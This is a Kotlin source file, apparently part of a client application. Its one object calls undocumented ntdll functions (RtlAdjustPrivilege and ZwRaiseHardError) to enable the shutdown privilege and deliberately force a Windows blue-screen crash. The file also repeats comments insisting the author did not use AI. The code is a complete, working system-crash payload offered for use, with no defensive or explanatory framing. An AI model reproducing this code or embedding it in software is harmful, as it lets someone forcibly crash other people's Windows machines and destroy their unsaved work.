package com.windowsbsod.client
/* 我没用AI!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!! */
/* 我没用AI!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!! */
/* 我没用AI!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!! */
/* 我没用AI!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!! */
import java.lang.foreign.Arena
import java.lang.foreign.FunctionDescriptor
import java.lang.foreign.Linker
import java.lang.foreign.MemorySegment
import java.lang.foreign.SymbolLookup
import java.lang.foreign.ValueLayout

class TriggerFailure(message: String) : Exception(message)
object WindowsBsodTrigger {
	private const val NTDLL = "ntdll.dll"
	private const val RTL_ADJUST_PRIVILEGE = "RtlAdjustPrivilege"
	private const val ZW_RAISE_HARD_ERROR = "ZwRaiseHardError"
	private const val NT_RAISE_HARD_ERROR = "NtRaiseHardError"
	private const val SE_SHUTDOWN_PRIVILEGE = 19
	private const val ERROR_STATUS = 0xC000020A.toInt()
	private const val OPTION_SHUTDOWN_SYSTEM = 6
	fun trigger() {
		val osName = System.getProperty("os.name", "")
		if (!osName.lowercase().contains("win")) {
			throw TriggerFailure("Only Windows 10/11 platforms are supported (current OS: $osName)")
		}

		try {
			Arena.ofConfined().use { arena ->
				val linker = Linker.nativeLinker()
				val ntdll = SymbolLookup.libraryLookup(NTDLL, arena)

				val adjustAddress = ntdll.find(RTL_ADJUST_PRIVILEGE).orElseThrow {
					TriggerFailure("Not found: $NTDLL!$RTL_ADJUST_PRIVILEGE")
				}
				val raiseAddress = ntdll.find(ZW_RAISE_HARD_ERROR).orElseGet {
					ntdll.find(NT_RAISE_HARD_ERROR).orElseThrow {
						TriggerFailure("Not found: $NTDLL!$ZW_RAISE_HARD_ERROR")
					}
				}

				val adjustPrivilege = linker.downcallHandle(
					adjustAddress,
					FunctionDescriptor.of(
						ValueLayout.JAVA_INT,
						ValueLayout.JAVA_INT,
						ValueLayout.JAVA_BYTE,
						ValueLayout.JAVA_BYTE,
						ValueLayout.ADDRESS
					)
				)
				/* 我没用AI!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!! */
				val raiseHardError = linker.downcallHandle(
					raiseAddress,
					FunctionDescriptor.of(
						ValueLayout.JAVA_INT,
						ValueLayout.JAVA_INT,
						ValueLayout.JAVA_INT,
						ValueLayout.JAVA_INT,
						ValueLayout.ADDRESS,
						ValueLayout.JAVA_INT,
						ValueLayout.ADDRESS
					)
				)

				val enabled = arena.allocate(ValueLayout.JAVA_BYTE)
				val privilegeStatus = adjustPrivilege.invokeWithArguments(
					SE_SHUTDOWN_PRIVILEGE,
					1.toByte(),
					0.toByte(),
					enabled
				) as Int
				if (privilegeStatus != 0) {
					throw TriggerFailure(
						"Start SeShutdownPrivilege Error (NTSTATUS ${hex(privilegeStatus)})；" +
							"User Not Allowed to Shutdown System"
					)
				}

				val response = arena.allocate(ValueLayout.JAVA_INT)
				val raiseStatus = raiseHardError.invokeWithArguments(
					ERROR_STATUS,
					0,
					0,
					MemorySegment.NULL,
					OPTION_SHUTDOWN_SYSTEM,
					response
				) as Int
				val responseValue = response.get(ValueLayout.JAVA_INT, 0)
				throw TriggerFailure(
					"ZwRaiseHardError returned but did not trigger blue screen (NTSTATUS ${hex(raiseStatus)}, response=$responseValue)"
				)
			}
		} catch (failure: TriggerFailure) {
			throw failure
		} catch (t: Throwable) {
			throw TriggerFailure("${t.javaClass.simpleName}: ${t.message ?: "Unknown error"}")
		}
	}

	private fun hex(status: Int): String =
		"0x" + status.toUInt().toString(16).uppercase().padStart(8, '0')
}
/* by qwe_1145 */
